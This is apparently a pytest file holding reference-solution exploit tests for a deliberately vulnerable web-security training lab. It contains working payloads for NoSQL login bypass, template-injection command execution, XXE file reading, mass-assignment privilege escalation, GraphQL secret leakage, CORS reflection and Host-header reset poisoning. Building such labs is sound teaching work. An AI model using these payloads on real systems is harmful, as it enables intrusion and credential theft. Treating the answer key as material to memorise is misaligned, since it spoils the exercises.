"""
End-to-end exploit tests = reference solutions for wave-2 labs.

Skipped unless VULNLAB_URL points at a running instance:
    VULNLAB_URL=http://127.0.0.1:8080 pytest tests/test_integration_wave2.py
"""
from __future__ import annotations

import os

import httpx
import pytest

BASE = os.getenv("VULNLAB_URL")
pytestmark = pytest.mark.skipif(not BASE, reason="set VULNLAB_URL to run e2e")


def test_nosqli_operator_bypass():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/nosqli-login/login",
                   json={"username": "admin", "password": {"$ne": None}})
        assert r.json().get("authenticated_as") == "admin"
        assert c.get("/api/labs/nosqli-login/status").json()["solved"] is True


def test_ssti_rce():
    payload = "{{ cycler.__init__.__globals__.os.popen('cat /tmp/ssti_flag').read() }}"
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/ssti-notifications/preview", json={"template": payload})
        assert "FLAG{" in r.json()["rendered"]
        assert c.get("/api/labs/ssti-notifications/status").json()["solved"] is True


def test_xxe_file_read():
    body = (
        '<?xml version="1.0"?>\n'
        '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///tmp/xxe_secret">]>\n'
        "<invoice><note>&x;</note></invoice>"
    )
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/xxe-invoice-import/import", content=body,
                   headers={"Content-Type": "application/xml"})
        assert "XXE-SECRET" in r.json()["parsed_text"]
        assert c.get("/api/labs/xxe-invoice-import/status").json()["solved"] is True


def test_mass_assignment_privilege_escalation():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        c.post("/api/labs/mass-assignment-profile/reset")
        tok = c.post("/api/auth/login",
                     json={"username": "alice", "password": "password1"}).json()["access_token"]
        r = c.patch("/lab/mass-assignment-profile/profile",
                    headers={"Authorization": f"Bearer {tok}"},
                    json={"email": "alice@x.test", "role": "admin"})
        assert r.json()["updated"]["role"] == "admin"
        assert c.get("/api/labs/mass-assignment-profile/status").json()["solved"] is True


def test_graphql_introspection_and_exposure():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        intro = c.post("/lab/graphql-api/graphql",
                       json={"query": "{ __schema { types { name } } }"})
        assert "data" in intro.json()
        leak = c.post("/lab/graphql-api/graphql",
                      json={"query": "{ users { username passwordHash mfaSecret } }"})
        hashes = [u["passwordHash"] for u in leak.json()["data"]["users"]]
        assert any(h for h in hashes)
        assert c.get("/api/labs/graphql-api/status").json()["solved"] is True


def test_cors_origin_reflection():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.get("/lab/cors-origin-reflection/account",
                  headers={"Origin": "https://evil.example"})
        assert r.headers.get("access-control-allow-origin") == "https://evil.example"
        assert r.headers.get("access-control-allow-credentials") == "true"
        assert c.get("/api/labs/cors-origin-reflection/status").json()["solved"] is True


def test_host_header_reset_poisoning():
    with httpx.Client(base_url=BASE, timeout=10) as c:
        r = c.post("/lab/host-header-reset/reset", json={"username": "alice"},
                   headers={"Host": "evil.example"})
        assert "evil.example" in r.json()["reset_link"]
        assert c.get("/api/labs/host-header-reset/status").json()["solved"] is True
